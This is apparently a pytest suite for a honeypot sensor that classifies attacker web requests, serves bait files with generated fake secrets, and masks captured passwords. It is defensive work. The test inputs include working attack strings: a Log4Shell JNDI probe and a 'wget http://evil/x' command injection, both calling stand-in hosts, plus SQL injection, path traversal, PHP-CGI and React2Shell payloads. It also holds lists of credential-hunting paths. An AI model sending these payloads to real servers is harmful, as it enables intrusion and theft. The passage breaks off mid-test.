#!/usr/bin/env python3
"""Tests for the decoy sensor's pure logic and its theme. Run with pytest from the sensors directory."""

import json
import os
import re
import sys
from pathlib import Path

import pytest

sys.path.insert(0, os.path.dirname(__file__))
from signatures import EXPLOIT_SIGNATURES, LOGIN_PATHS, classify, is_login_attempt  # noqa: E402

from outbox import RateCap  # noqa: E402

from decoy_sensor import (  # noqa: E402
    BAIT_DIR,
    BAIT_PAGES,
    DEFAULT_THEME_DIR,
    PAGE_FILL_INS,
    Site,
    _State,
    _load_passwords,
    asset_cache_control,
    bait_key,
    client_ip,
    content_type_for,
    fill,
    http_fingerprint,
    load_theme,
    origin_host,
    read_site,
    site_fill_ins,
    site_slug,
    theme_dir_for,
    visitor_host,
    mask_form,
    mask_value,
    parse_form,
    password_key,
    resolve_route,
)

COMMON = {"password", "123456", "admin"}
THEME = load_theme(DEFAULT_THEME_DIR)   # Bawls Inc., for the tests about its own pages

# Every built-in theme, for the rules they all follow.
THEMES_DIR = DEFAULT_THEME_DIR.parent
BUILT_IN = sorted(path.name for path in THEMES_DIR.iterdir() if (path / "theme.json").is_file())
each_theme = pytest.mark.parametrize("theme", [load_theme(THEMES_DIR / name) for name in BUILT_IN], ids=BUILT_IN)
KIT = Path(__file__).resolve().parent.parent / "bin" / "theme-kit" / "kit.py"


def theme_files(theme, *suffixes: str) -> list[tuple[str, str]]:
    """(name relative to the theme, text) for its files with these suffixes."""
    return [(str(path.relative_to(theme.root)), path.read_text(encoding="utf-8"))
            for path in sorted(theme.root.rglob("*")) if path.is_file() and path.suffix in suffixes]


# --- classify -------------------------------------------------------------

def test_a_normal_browser_request_is_benign():
    ua = "Mozilla/5.0 (X11; Linux x86_64) Firefox/142.0"
    assert classify("GET", "/products", "", "", ua) == "benign"


def test_a_scanner_user_agent_is_flagged():
    assert classify("GET", "/", "", "", "Mozilla/5.00 (Nikto/2.5.0)") == "scanner_ua"
    assert classify("GET", "/", "", "", "curl/8.5.0") == "scanner_ua"


def test_probing_sensitive_paths_is_dirbust():
    assert classify("GET", "/.env", "", "", "x") == "dirbust"
    assert classify("GET", "/wp-content/debug.log", "", "", "x") == "dirbust"


def test_posting_to_a_fake_login_is_login():
    assert classify("POST", "/wp-login.php", "", "log=admin&pwd=admin", "x") == "login"


def test_sql_injection_markers_win_over_dirbust():
    sig = classify("GET", "/products", "id=1 union select password from users", "", "x")
    assert sig == "sqli"


def test_path_traversal_is_detected():
    assert classify("GET", "/static", "file=../../../../etc/passwd", "", "x") == "traversal"


def test_log4shell_is_cve_probe_and_outranks_everything():
    # jndi in the UA-ish header space; even with a scanner UA it stays cve_probe.
    sig = classify("GET", "/", "x=${jndi:ldap://evil/a}", "", "sqlmap/1.7")
    assert sig == "cve_probe"


def test_command_injection_is_rce():
    assert classify("GET", "/cgi", "x=1;wget http://evil/x", "", "x") == "rce"


def test_url_encoded_payloads_are_decoded_before_matching():
    # A real scanner sends curl's UA with an encoded payload; the severe
    # signature must still win over scanner_ua.
    assert classify("GET", "/x", "id=1%20union%20select%20p", "", "curl/8") == "sqli"
    assert classify("GET", "/a", "x=%24%7Bjndi%3Aldap%3A%2F%2Fe%2Fa%7D", "", "curl/8") == "cve_probe"


def test_androxgh0st_is_a_cve_probe():
    # The botnet POSTs 0x[]=androxgh0st to / hunting Laravel debug mode.
    assert classify("POST", "/", "", "0x%5B%5D=androxgh0st", "") == "cve_probe"


def test_product_exploit_paths_are_cve_probes_matched_exactly():
    # Found by the overview's unrecognised-probes digest. These ban.
    ua = "Mozilla/5.0"
    for path in ("/developmentserver/metadatauploader", "/remote/login", "/debug/default/view",
                 "/web/debug/default/view", "/mcp", "/mcp/", "/api/mcp", "/sse", "/SSE"):
        assert classify("GET", path, "", "", ua) == "cve_probe", path
    assert classify("GET", "/remote/login", "lang=en", "", ua) == "cve_probe"
    assert classify("POST", "/developmentserver/metadatauploader", "CONTENTTYPE=MODEL", "", ua) == "cve_probe"
    # React2Shell posts its payload to any page, the site's own included.
    react2shell = ('------x\r\nContent-Disposition: form-data; name="0"\r\n\r\n'
                   '{"then": "$1:__proto__:then", "status": "resolved_model"}\r\n------x--')
    assert classify("POST", "/", "", react2shell, ua, THEME.pages, THEME.logins) == "cve_probe"
    # Only the exact path, so a real site's own pages never trip a ban.
    for path in ("/assessment", "/sse-events", "/mcp-guide", "/docs/mcp", "/remote/login-help", "/debug"):
        assert classify("GET", path, "", "", ua) == "benign", path


def test_product_hunting_and_php_cgi_injection_are_cve_probes():
    # Found by the digest: the PHP-CGI soft-hyphen exploit and product-hunting paths. These ban.
    ua = "Mozilla/5.0"
    assert classify("POST", "/", "%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "", ua) == "cve_probe"
    for path in ("/+CSCOE+/logon.html", "/+CSCOT+/oem-customization",
                 "/ecp/Current/exporttool/microsoft.exchange.ediscovery.exporttool.application",
                 "/s/7343e2833313e28373e253/_/;/META-INF/maven/com.atlassian.jira/jira-webapp-dist/pom.properties",
                 "/@fs/proc/self/environ", "/_nuxt/@fs/proc/self/environ", "/___proxy_subdomain_whm/login"):
        assert classify("GET", path, "", "", ua) == "cve_probe", path
    for path in ("/ecp", "/support/ecp-guide", "/fs/files", "/proxy"):
        assert classify("GET", path, "", "", ua) == "benign", path


def test_exposed_config_and_tooling_probes_are_dirbust_and_never_ban():
    ua = "Mozilla/5.0"
    for path in ("/web.config", "/.pgpass", "/.my.cnf", "/.htpasswd", "/terraform.tfstate",
                 "/sites/default/settings.php", "/application.properties", "/database.yml", "/sftp-config.json",
                 "/.ftpconfig", "/.idea/WebServers.xml", "/sendgrid.env", "/aws.env", "/env-config.js",
                 "/v2/_catalog", "/telescope/requests", "/trace.axd", "/@vite/env"):
        assert classify("GET", path, "", "", ua) == "dirbust", path
        assert "dirbust" not in EXPLOIT_SIGNATURES


def test_secret_hunting_and_wordpress_recon_are_dirbust_and_never_ban():
    ua = "Mozilla/5.0"
    for method, path, query in (
        ("GET", "/appsettings.Production.json", ""), ("GET", "/.npmrc", ""), ("GET", "/credentials.json", ""),
        ("GET", "/secrets.yml", ""), ("GET", "/.DS_Store", ""), ("GET", "/.config/gcloud/credentials.db", ""),
        ("GET", "/.azure/accessTokens.json", ""), ("GET", "/.vscode/sftp.json", ""), ("GET", "/docker-compose.yml", ""),
        ("GET", "/.s3cfg", ""), ("GET", "/env.prod.js", ""), ("GET", "/", "url=.env"), ("GET", "/info.php", ""),
        ("GET", "/login", "pp=enable&pp=env"), ("GET", "/status", "full=true"),
        ("GET", "/wp-json/wp/v2/users", "per_page=50"), ("POST", "/", "rest_route=/batch/v1"),
        ("GET", "/wp-sitemap-users-1.xml", ""), ("GET", "/author-sitemap.xml", ""),
        ("GET", "/.config/llm/credentials", ""), ("GET", "/.claude/settings.local.json", ""),
        ("GET", "/.cursor/mcp.json", ""), ("GET", "/.llm/credentials", ""), ("GET", "/wp-config.php", ""),
        ("GET", "/.netrc", ""), ("GET", "/.pypirc", ""), ("GET", "/.travis.yml", ""), ("GET", "/parameters.yml", ""),
        ("GET", "/settings.py", ""), ("GET", "/storage/logs/laravel.log", ""), ("GET", "/", "author=1&feed=rss2"),
        ("POST", "/graphql", ""), ("POST", "/api/graphql", ""),
    ):
        assert classify(method, path, query, "", ua) == "dirbust", (method, path, query)
    assert "dirbust" not in EXPLOIT_SIGNATURES


@each_theme
def test_the_decoys_own_pages_are_never_flagged(theme):
    for path in theme.pages:
        assert classify("GET", path, "", "", "Mozilla/5.0 Firefox/142.0", theme.pages, theme.logins) == "benign", path


def test_every_credential_post_is_a_login_attempt_whatever_its_signature():
    assert is_login_attempt("POST", "/phpmyadmin/index.php")
    assert is_login_attempt("POST", "/administrator/index.php")
    assert not is_login_attempt("GET", "/wp-login.php")
    assert not is_login_attempt("POST", "/contact")
    # A payload in the username still classifies as the attack...
    assert classify("POST", "/wp-login.php", "", "log=admin'+or+1=1--&pwd=x", "") == "sqli"
    # ...while is_login_attempt keeps it on the Credentials page.


def test_a_visitors_message_on_a_site_form_is_never_an_exploit():
    # A no-JS visitor submitting /contact: quotes, dashes and a backtick in
    # free text must not read as sqli/rce (exploits are banned).
    body = "name=Pat&message=I+said+%27hi%27+--+and+used+a+%60backtick%60+%24%28lol%29"
    assert classify("POST", "/contact", "", body, "Mozilla/5.0 Firefox/142.0", THEME.pages) == "benign"


def test_the_themes_sign_in_form_is_a_login_decoded_like_any_other():
    ua = "Mozilla/5.0 Firefox/142.0"
    body = "email=pat%40example.com&password=x"
    assert classify("POST", "/portal", "", body, ua, THEME.pages, THEME.logins) == "login"
    assert is_login_attempt("POST", "/portal", THEME.logins)
    assert not is_login_attempt("GET", "/portal", THEME.logins)
    assert not is_login_attempt("POST", "/portal")   # without the theme's logins it's just a page
    # Only bots post it (a browser's script stops the submit), so a payload in
    # the email field is the attack, as on the bait logins.
    attack = "email=admin%27+or+1%3D1--&password=x"
    assert classify("POST", "/portal", "", attack, ua, THEME.pages, THEME.logins) == "sqli"


def test_bawls_incs_sign_in_buttons_go_to_its_portal():
    for name, html in theme_files(THEME, ".html"):
        assert '<a class="btn ghost sm" href="/portal">Sign in</a>' in html, f"{name}: Sign in link"
    failed = (THEME.root / THEME.logins["/portal"]).read_text(encoding="utf-8")
    assert '<p class="form-msg bad" role="alert">Incorrect email or password.</p>' in failed


@each_theme
def test_sign_in_forms_post_to_the_themes_logins_and_never_leave_a_browser(theme):
    # The README's privacy promise: a visitor's typing never reaches the decoy
    # (the theme's script stops every data-demo form). Only clients that post
    # a form directly (bots) are recorded, at one of the theme's logins.
    for name, html in theme_files(theme, ".html"):
        for tag in re.findall(r"<form\b[^>]*>", html, re.IGNORECASE):
            assert "data-demo" in tag, f"{name}: {tag}"
        if 'type="password"' in html:
            for tag in re.findall(r'<form[^>]*method="post"[^>]*>', html, re.IGNORECASE):
                action = re.search(r'action="([^"]+)"', tag).group(1)
                assert action in theme.logins, f"{name} posts to {action}, not one of the theme's logins"
    for page in theme.logins.values():
        assert 'role="alert"' in (theme.root / page).read_text(encoding="utf-8"), f"{page} says nothing failed"
    if any("data-demo" in html for _, html in theme_files(theme, ".html")):
        scripts = "".join(text for _, text in theme_files(theme, ".js"))
        assert "form[data-demo]" in scripts and "preventDefault" in scripts


@each_theme
def test_long_paragraphs_never_end_on_a_lone_word(theme):
    # CSS balances short blocks; browsers stop balancing long ones (on phones),
    # so a longer paragraph keeps its last three words together with &nbsp;
    # (two when three would run past 24 characters and risk overflowing).
    # Fix with: python3 bin/theme-kit/kit.py build (or finish DIR, for a hand-made theme)
    for name, html in theme_files(theme, ".html"):
        for m in re.finditer(r"<(p|li|blockquote)\b[^>]*>(.*?)</\1>", html, re.S):
            text = re.sub(r"<[^>]+>", "", m.group(2)).replace("&nbsp;", " ").rstrip()
            words = re.findall(r"[^\s ]+", text)
            if len(words) < 12:
                continue
            joined = 3 if len(" ".join(words[-3:])) <= 24 else 2
            tail = re.split(r"[ \t\r\n]+", text)[-1]
            assert len(re.findall(r"[^ ]+", tail)) >= joined, \
                f"{name}: \"...{text[-40:]}\" can end on a lone word (run bin/theme-kit/kit.py)"


@each_theme
def test_every_inline_svg_has_its_own_size(theme):
    # Without width/height an inline SVG fills the page until the stylesheet
    # lands, so a slow or early paint flashes a giant logo.
    for name, html in theme_files(theme, ".html"):
        for tag in re.findall(r"<svg\b[^>]*>", html):
            assert re.search(r'\swidth="\d+"', tag) and re.search(r'\sheight="\d+"', tag), f"{name}: {tag}"


@each_theme
def test_every_asset_link_carries_the_files_current_hash(theme):
    # Versioned assets are cached for a year (immutable), so a link must change
    # whenever its file does. Fix with: python3 bin/theme-kit/kit.py build (or finish DIR)
    import hashlib
    for name, html in theme_files(theme, ".html"):
        refs = re.findall(r'(?:href|src)="/assets/([^"]*)"', html)
        if (theme.root / "assets").is_dir():
            assert refs, f"{name} links no assets"
        for ref in refs:
            rel, _, version = ref.partition("?v=")
            current = hashlib.sha256((theme.root / "assets" / rel).read_bytes()).hexdigest()[:10]
            assert version == current, f"{name}: /assets/{ref} should be ?v={current} (run bin/theme-kit/kit.py)"


def test_only_versioned_assets_are_cached_for_long():
    assert "immutable" in asset_cache_control("v=35e9a62d0f")
    assert "max-age=31536000" in asset_cache_control("v=35e9a62d0f")
    assert asset_cache_control("") is None


@each_theme
def test_a_themes_scripts_never_talk_to_the_network(theme):
    # The privacy promise behind the demo forms and the support chat: what a
    # visitor types stays in their browser. No way to send it may creep in.
    for name, script in theme_files(theme, ".js"):
        for api in ("fetch(", "XMLHttpRequest", "sendBeacon", "WebSocket", "EventSource",
                    "RTCPeerConnection", "new Image", ".submit(", "import("):
            assert api not in script, f"{name} uses {api}"
        assert not re.search(r"\baction=", script), f"{name} builds a form that posts somewhere"


@each_theme
def test_a_theme_loads_nothing_from_other_websites(theme):
    # Every visit stays between the visitor and this server: no fonts, scripts,
    # images or styles from anywhere else (and nothing for them to report).
    for name, text in theme_files(theme, ".html", ".css", ".js", ".svg"):
        text = re.sub(r"<!DOCTYPE[^>]*>|xmlns=\"[^\"]*\"", "", text)
        for found in re.findall(r"""(?:src|href|action)\s*=\s*["']?(?:https?:)?//[^"'\s>]*|url\(\s*["']?(?:https?:)?//[^)]*|@import""", text, re.I):
            raise AssertionError(f"{name} loads {found}")


def test_links_in_the_theme_script_go_somewhere():
    script = (THEME.root / "assets" / "site.js").read_text(encoding="utf-8")
    hrefs = re.findall(r'href="(/[^"#]*)', script)
    assert hrefs, "expected the chat replies to link somewhere"
    for href in hrefs:
        assert href in THEME.pages, f"site.js links to {href}, which 404s"


@each_theme
def test_every_link_in_the_theme_goes_somewhere(theme):
    ids = {}
    for path, filename in theme.pages.items():
        if filename.endswith(".html"):
            ids[path] = set(re.findall(r'id="([^"]+)"', (theme.root / filename).read_text(encoding="utf-8")))
    for name, html in theme_files(theme, ".html"):
        for href in re.findall(r'href="(/[^"]*)"', html):
            path, _, fragment = href.partition("#")
            path = path.partition("?")[0]
            if path.startswith("/assets/"):
                assert (theme.root / path.lstrip("/")).is_file(), f"{name}: {href}"
                continue
            assert path in theme.pages, f"{name} links to {href}, which 404s"
            if fragment:
                assert fragment in ids.get(path, set()), f"{name} links to {href}: no such anchor"


@each_theme
def test_a_theme_says_only_the_fill_ins_the_decoy_knows(theme):
    said = set()
    for name, text in theme_files(theme, ".html", ".htm", ".txt", ".xml"):
        for fill_in in re.findall(r"\{\{([a-z_]+)\}\}", text):
            assert fill_in in PAGE_FILL_INS, f"{name} says {{{{{fill_in}}}}}, which a page never gets"
            said.add(fill_in)
    # A theme that names the site says so, so it's never served nameless.
    assert ("site_name" in said) == theme.named, "named in theme.json must match saying {{site_name}}"


@each_theme
def test_only_bawls_inc_gives_the_product_away(theme):
    if theme.fixed_name == "Bawls Inc.":
        return
    for name, text in theme_files(theme, ".html", ".css", ".js", ".txt", ".xml", ".svg", ".json"):
        if name == "theme.json":
            continue   # never served
        for giveaway in ("bawls", "honeypot", "decoy", "tripwire"):
            assert giveaway not in text.lower(), f"{name} says {giveaway!r}"


@each_theme
def test_robots_and_sitemap_name_no_domain_of_their_own(theme):
    for filename in ("robots.txt", "sitemap.xml"):
        if (theme.root / filename).is_file():
            text = (theme.root / filename).read_text()
            assert not re.search(r"https?://", text.replace("http://www.sitemaps.org/schemas", "")), filename


def test_kit_themes_on_disk_are_what_their_theme_files_build():
    # Generated themes are edited in bin/theme-kit/themes/, never by hand.
    import importlib.util
    spec = importlib.util.spec_from_file_location("theme_kit", KIT)
    kit = importlib.util.module_from_spec(spec)
    sys.modules["theme_kit"] = kit   # its dataclasses look themselves up there
    spec.loader.exec_module(kit)
    assert set(kit.theme_modules()) <= set(BUILT_IN)
    for name in kit.theme_modules():
        assert kit.on_disk(THEMES_DIR / name) == kit.built(name), f"{name} is stale: run bin/theme-kit/kit.py build {name}"


def test_every_fake_login_form_posts_to_a_served_login_path():
    site = str(BAIT_DIR)
    forms = 0
    for name in sorted(os.listdir(site)):
        if not name.endswith(".html"):
            continue
        html = open(os.path.join(site, name), encoding="utf-8").read()
        if 'type="password"' not in html or name == "browser-check.html":
            continue
        for action in re.findall(r'<form[^>]*method="post"[^>]*action="([^"]+)"', html, re.IGNORECASE):
            forms += 1
            assert action in LOGIN_PATHS, f"{name} posts to {action}, not a login path"
            assert resolve_route(action, THEME)[2] == "bait", f"{name} posts to {action}, which 404s"
    assert forms >= 3


# --- themes ---------------------------------------------------------------

def test_the_default_theme_is_complete():
    assert THEME.name == "Bawls Inc."
    assert THEME.pages["/"] == "index.html" and "/investors" in THEME.flaky
    for filename in [*THEME.pages.values(), *THEME.logins.values(), THEME.not_found, THEME.unavailable]:
        assert (THEME.root / filename).is_file(), filename
    # Every bait file exists, and none of it lives in the theme.
    for filename, _ in BAIT_PAGES.values():
        assert (BAIT_DIR / filename).is_file(), filename
        assert not (THEME.root / filename).exists(), f"bait {filename} leaked into the theme"


def _write_theme(root, pages, files, logins=None):
    import json
    root.mkdir(parents=True)
    for name in files:
        (root / name).write_text("<h1>x</h1>")
    data = {"name": "T", "pages": pages, "not_found": "404.html", "unavailable": "503.html"}
    if logins is not None:
        data["logins"] = logins
    (root / "theme.json").write_text(json.dumps(data))


def test_a_broken_theme_is_rejected():
    import tempfile
    from pathlib import Path
    with tempfile.TemporaryDirectory() as tmp:
        tmp = Path(tmp)
        _write_theme(tmp / "ok", {"/": "index.html"}, ["index.html", "404.html", "503.html"])
        assert load_theme(tmp / "ok").pages == {"/": "index.html"}
        assert load_theme(tmp / "ok").logins == {}   # "logins" is optional
        page, errors = {"/": "index.html"}, ["index.html", "404.html", "503.html"]
        for name, pages, files, logins in (
            ("missing", {"/": "index.html"}, ["404.html", "503.html"], None),                      # page file absent
            ("escape", {"/": "../ok/index.html"}, ["404.html", "503.html"], None),                 # path leaves the theme
            ("bait", {"/wp-login.php": "index.html"}, errors, None),                               # shadows bait
            ("login-missing", page, errors, {"/signin": "failed.html"}),                           # failed page absent
            ("login-bait", page, errors + ["failed.html"], {"/wp-login.php": "failed.html"}),      # shadows bait
        ):
            _write_theme(tmp / name, pages, files, logins)
            try:
                load_theme(tmp / name)
            except ValueError:
                continue
            raise AssertionError(f"{name} theme was accepted")


# --- resolve_route --------------------------------------------------------

def test_known_pages_map_to_site_files():
    assert resolve_route("/", THEME) == (200, "index.html", "page")
    assert resolve_route("/products", THEME) == (200, "products.html", "page")


def test_a_sign_in_post_gets_the_failed_sign_in_page():
    assert resolve_route("/portal", THEME) == (200, "portal.html", "page")
    assert resolve_route("/portal", THEME, "POST") == (200, "portal-failed.html", "page")
    # Other pages answer a POST the way they answer a GET.
    assert resolve_route("/contact", THEME, "POST") == (200, "contact.html", "page")


def test_bait_paths_serve_plausible_pages():
    assert resolve_route("/wp-login.php", THEME) == (200, "wp-login.html", "bait")
    assert resolve_route("/.env", THEME) == (200, "dotenv.txt", "bait")


def test_new_bait_and_known_paths_resolve():
    assert resolve_route("/.git/HEAD", THEME)[2] == "bait"
    assert resolve_route("/actuator/env", THEME) == (200, "actuator-env.json", "bait")
    assert resolve_route("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", THEME)[2] == "bait"
    assert resolve_route("/sitemap.xml", THEME) == (200, "sitemap.xml", "page")
    assert resolve_route("/favicon.ico", THEME) == (200, "favicon.svg", "page")
    # built-out corporate pages (clean URLs)
    assert resolve_route("/pricing", THEME) == (200, "pricing.html", "page")
    assert resolve_route("/products/ball-pro", THEME) == (200, "product-ball-pro.html", "page")
    assert resolve_route("/press/series-b", THEME) == (200, "news-series-b.html", "page")


def test_content_type_by_extension():
    assert "json" in content_type_for("x.json")
    assert content_type_for("favicon.svg") == "image/svg+xml"
    assert content_type_for("sitemap.xml").startswith("application/xml")
    assert content_type_for("index.html").startswith("text/html")
    assert content_type_for("assets/site.css").startswith("text/css")
    assert content_type_for("assets/site.js").startswith("text/javascript")


def test_unknown_paths_get_the_branded_404():
    assert resolve_route("/this-does-not-exist", THEME) == (404, "404.html", "error")


# --- client_ip ------------------------------------------------------------

def test_the_socket_peer_is_used_when_not_behind_the_proxy():
    # A direct client (peer is not the trusted proxy) — XFF is ignored.
    assert client_ip("203.0.113.9", "1.2.3.4", "127.0.0.1") == "203.0.113.9"


def test_a_forged_forwarded_header_cannot_spoof_the_source():
    # Behind the proxy (peer 127.0.0.1): the proxy appends the true client last,
    # so a client-forged left-hand value does not win.
    xff = "9.9.9.9, 203.0.113.50"  # "9.9.9.9" is the forged part
    assert client_ip("127.0.0.1", xff, "127.0.0.1") == "203.0.113.50"


def test_forwarded_header_is_used_only_from_the_trusted_proxy():
    assert client_ip("127.0.0.1", "198.51.100.7", "127.0.0.1") == "198.51.100.7"


# --- masking --------------------------------------------------------------

def test_a_common_password_is_kept_as_dictionary_data():
    assert mask_value("pwd", "password", COMMON) == "password"


def test_an_uncommon_secret_is_masked_to_its_length_and_a_fingerprint():
    key = password_key("decoy-token")
    masked = mask_value("pwd", "Tr0ub4dour&3xtra", COMMON, key)
    assert masked.startswith("[masked:16 chars #") and masked.endswith("]")
    assert "Tr0ub4dour" not in masked
    # The same password gives the same fingerprint, so repeats can be counted...
    assert mask_value("pwd", "Tr0ub4dour&3xtra", COMMON, key) == masked
    assert mask_value("pwd", "Tr0ub4dour&3xtrb", COMMON, key) != masked
    # ...and it's keyed: without the decoy's token it can't be checked against a wordlist.
    assert mask_value("pwd", "Tr0ub4dour&3xtra", COMMON, password_key("another-token")) != masked


def test_the_common_list_is_the_published_top_passwords_without_its_comments():
    common = _load_passwords(Path(DEFAULT_THEME_DIR).parent.parent / "common_passwords.txt")
    assert len(common) > 15000
    assert {"123456", "qwerty", "letmein", "dragon", "iloveyou"} <= common
    assert not any(pw.startswith("#") for pw in common)


def test_non_secret_fields_pass_through():
    assert mask_value("username", "bob", COMMON) == "bob"


def test_mask_form_applies_per_field():
    form = {"log": "admin", "pwd": "hunter2longsecret", "api_key": "123456"}
    masked = mask_form(form, COMMON, password_key("decoy-token"))
    assert masked["log"] == "admin"
    assert masked["pwd"].startswith("[masked:17 chars #")
    assert masked["api_key"] == "123456"  # on the common list, kept


def test_http_fingerprint_is_stable_for_the_same_shape():
    a = http_fingerprint("GET", "HTTP/1.1", ["Host", "User-Agent", "Accept"], "*/*", "gzip", "en")
    b = http_fingerprint("GET", "HTTP/1.1", ["Host", "User-Agent", "Accept"], "*/*", "gzip", "en")
    assert a == b and len(a) == 16


def test_http_fingerprint_changes_with_header_order():
    # Same headers, different order — a real tell between a browser and a tool.
    browserish = http_fingerprint("GET", "HTTP/1.1", ["Host", "User-Agent", "Accept", "Accept-Language", "Accept-Encoding"], "text/html", "gzip, br", "en-US")
    toolish = http_fingerprint("GET", "HTTP/1.1", ["User-Agent", "Host", "Accept"], "*/*", "", "")
    assert browserish != toolish


def test_parse_form_reads_urlencoded_and_ignores_other_bodies():
    assert parse_form(b"log=admin&pwd=x", "application/x-www-form-urlencoded") == {"log": "admin", "pwd": "x"}
    assert parse_form(b"{\"a\":1}", "application/json") == {}


def test_flood_cap_suppresses_overflow_and_summarizes_once():
    os.environ["DECOY_MAX_PER_MIN"] = "3"
    try:
        st = _State()
        ip = "203.0.113.200"
        assert [st.should_ship(ip) for _ in range(5)] == [True, True, True, False, False]
        summary = st.drain_suppressed()
        assert len(summary) == 1
        assert summary[0]["src_ip"] == ip
        assert summary[0]["raw"]["suppressed"] == 2
        assert summary[0]["raw"]["signature"] == "flood"
        assert st.drain_suppressed() == []  # draining resets the counter
    finally:
        del os.environ["DECOY_MAX_PER_MIN"]


def test_a_flood_from_minutes_ago_is_still_summarized_then_forgotten():
    cap = RateCap(2)
    for _ in range(9):
        cap.allow("9.9.9.9", now=60.0)          # 2 allowed, 7 turned away, in minute 1
    cap.allow("1.1.1.1", now=360.0)             # minute 6

    assert cap.drain(now=360.0) == [("9.9.9.9", 7)]
    assert "9.9.9.9" not in cap.sources and "1.1.1.1" in cap.sources
    assert cap.drain(now=360.0) == []           # reported once


def _origin(payload: bytes, host: str, filename: str) -> bytes:
    return fill(payload, {"origin": "https://" + origin_host(host, "203.0.113.5")}, filename)


def test_robots_and_sitemap_name_the_host_that_was_asked_for():
    filled = _origin((DEFAULT_THEME_DIR / "sitemap.xml").read_bytes(), "decoy.example", "sitemap.xml")
    assert b"<loc>https://decoy.example/products</loc>" in filled
    assert b"{{origin}}" not in filled
    robots = _origin((DEFAULT_THEME_DIR / "robots.txt").read_bytes(), "decoy.example:8443", "robots.txt")
    assert b"Sitemap: https://decoy.example:8443/sitemap.xml" in robots


def test_a_hostile_host_header_is_not_reflected():
    for host in ['evil.example"><script>', "a b", "", "x" * 300, "host/path"]:
        assert origin_host(host, "203.0.113.5") == "203.0.113.5"
        assert visitor_host(host, "203.0.113.5") == "203.0.113.5"
    assert origin_host("", "2001:db8::5") == "[2001:db8::5]"


def test_files_without_the_placeholder_are_untouched():
    assert _origin(b"<h1>Bawls</h1>", "decoy.example", "index.html") == b"<h1>Bawls</h1>"


def test_the_default_themes_robots_and_sitemap_name_no_domain_of_their_own():

    robots = (DEFAULT_THEME_DIR / "robots.txt").read_text()
    assert "Sitemap: {{origin}}/sitemap.xml" in robots
    assert "Disallow: /portal" in robots
    locations = re.findall(r"<loc>([^<]*)</loc>", (DEFAULT_THEME_DIR / "sitemap.xml").read_text())
    assert locations and all(loc.startswith("{{origin}}/") for loc in locations)


# --- fill-ins and bait ------------------------------------------------------

def _bait(name: str = "", token: str = "install-one", host: str = "www.northbeam.test") -> dict[str, str]:
    """Every bait file as served for a site with this name, on the install with this token."""
    values = {**site_fill_ins(name, bait_key(token)),
              "host": visitor_host(host, "203.0.113.5"), "origin": f"https://{host}", "year": "2026"}
    return {path.name: fill(path.read_bytes(), values, path.name).decode() for path in BAIT_DIR.iterdir()}


def test_secret_shaped_bait_is_assembled_only_when_served():
    for path in BAIT_DIR.iterdir():
        on_disk = path.read_text()
        assert "_live_" not in on_disk and not re.search(r"AKIA[A-Z2-7]{16}", on_disk), path.name
    served = _bait("Northbeam Software")
    assert re.fullmatch(r"sk_live_[0-9A-Za-z]{24}", json.loads(served["config-json.json"])["secret_key"])
    assert re.search(r"^aws_access_key_id = AKIA[A-Z2-7]{16}$", served["aws-credentials.txt"], re.M)
    assert re.search(r"^aws_secret_access_key = [A-Za-z0-9+/]{40}$", served["aws-credentials.txt"], re.M)
    key = served["id-rsa.txt"].splitlines()
    assert key[0] == "-----BEGIN OPENSSH PRIVATE KEY-----" and key[-1] == "-----END OPENSSH PRIVATE KEY-----"
    assert all(re.fullmatch(r"[A-Za-z0-9+/]{1,70}", line) for line in key[1:-1]) and len(key) > 5
    for filename, text in served.items():
        assert "{{" not in text, filename
    for filename in ("config-json.json", "actuator-env.json", "vscode-sftp.json"):
        json.loads(served[filename])


def test_bait_gives_no_install_away():
    # Neither the product nor the fact that it's bait, whatever the site is called.
    for name in ("", "Northbeam Software"):
        for filename, text in _bait(name).items():
            for giveaway in ("bawls", "honeypot", "decoy", "not-a-real", "notreal", "example"):
                assert giveaway not in text.lower(), f"{filename} says {giveaway!r}"


def test_bait_takes_the_sites_name_and_differs_from_install_to_install():
    one = _bait("Northbeam Software", "install-one")
    assert one == _bait("Northbeam Software", "install-one")            # the same every time on one install
    other = _bait("Northbeam Software", "install-two")
    for filename in ("dotenv.txt", "aws-credentials.txt", "id-rsa.txt"):
        assert one[filename] != other[filename], filename                 # never the same on two installs
    env = one["dotenv.txt"]
    assert 'APP_NAME="Northbeam Software"' in env and "APP_URL=https://www.northbeam.test" in env
    assert re.search(r"^DB_DATABASE=northbeam_\w+$", env, re.M)
    assert "git@www.northbeam.test:northbeam/website.git" in one["gitconfig.txt"]
    assert "Apache Server Status for www.northbeam.test" in one["server-status.html"]
    # A site with no name still gets bait that reads like an ordinary app.
    assert 'APP_NAME="Laravel"' in _bait("")["dotenv.txt"]


def test_bawls_inc_names_itself():
    assert THEME.fixed_name == "Bawls Inc."
    assert 'APP_NAME="Bawls Inc."' in _bait("Bawls Inc.")["dotenv.txt"]
    assert _State().static_fill_ins["site_name"] == "Bawls Inc."   # the installer's theme, no site file


def test_a_site_name_becomes_the_short_name_a_developer_would_use():
    assert site_slug("Bawls Inc.") == "bawls"
    assert site_slug("Northbeam Software") == "northbeam"
    assert site_slug("A1 Plumbing LLC") == "a1plumbing"
    assert site_slug("Smith & Jones") == "smith"
    assert site_slug("") == ""


def test_the_host_a_page_names_is_the_one_the_visitor_asked_for():
    assert visitor_host("Shop.Example:8443", "203.0.113.5") == "shop.example"
    assert visitor_host("203.0.113.5", "203.0.113.5", "acme.test") == "acme.test"   # came by address
    assert visitor_host("203.0.113.5", "203.0.113.5") == "203.0.113.5"
    assert visitor_host("bad host!", "2001:db8::5") == "2001:db8::5"


def test_fill_ins_are_escaped_for_the_file_they_land_in():
    values = {"site_name": "Smith & O'Neil"}
    assert fill(b"<h1>{{site_name}}</h1>", values, "index.html") == b"<h1>Smith &amp; O&#x27;Neil</h1>"
    assert json.loads(fill(b'{"n": "{{site_name}}"}', {"site_name": 'say "hi"'}, "x.json")) == {"n": 'say "hi"'}
    assert fill(b"APP={{site_name}}", values, "dotenv.txt") == b"APP=Smith & O'Neil"
    # Names it doesn't know, and other templates an uploaded site may carry, are left alone.
    assert fill(b"{{ user.name }} {{unknown}}", values, "index.html") == b"{{ user.name }} {{unknown}}"


def test_a_page_never_gets_the_baits_made_up_secrets():
    assert PAGE_FILL_INS == {"site_name", "host", "origin", "year"}


# --- the site file ----------------------------------------------------------

def test_the_consoles_site_file_is_read_strictly(tmp_path):
    path = tmp_path / "site.json"

    def site(**data: object) -> Site:
        path.write_text(json.dumps(data))
        return read_site(path)

    assert site(theme="bawls-inc", name="Northbeam Software", domain="Northbeam.test") == \
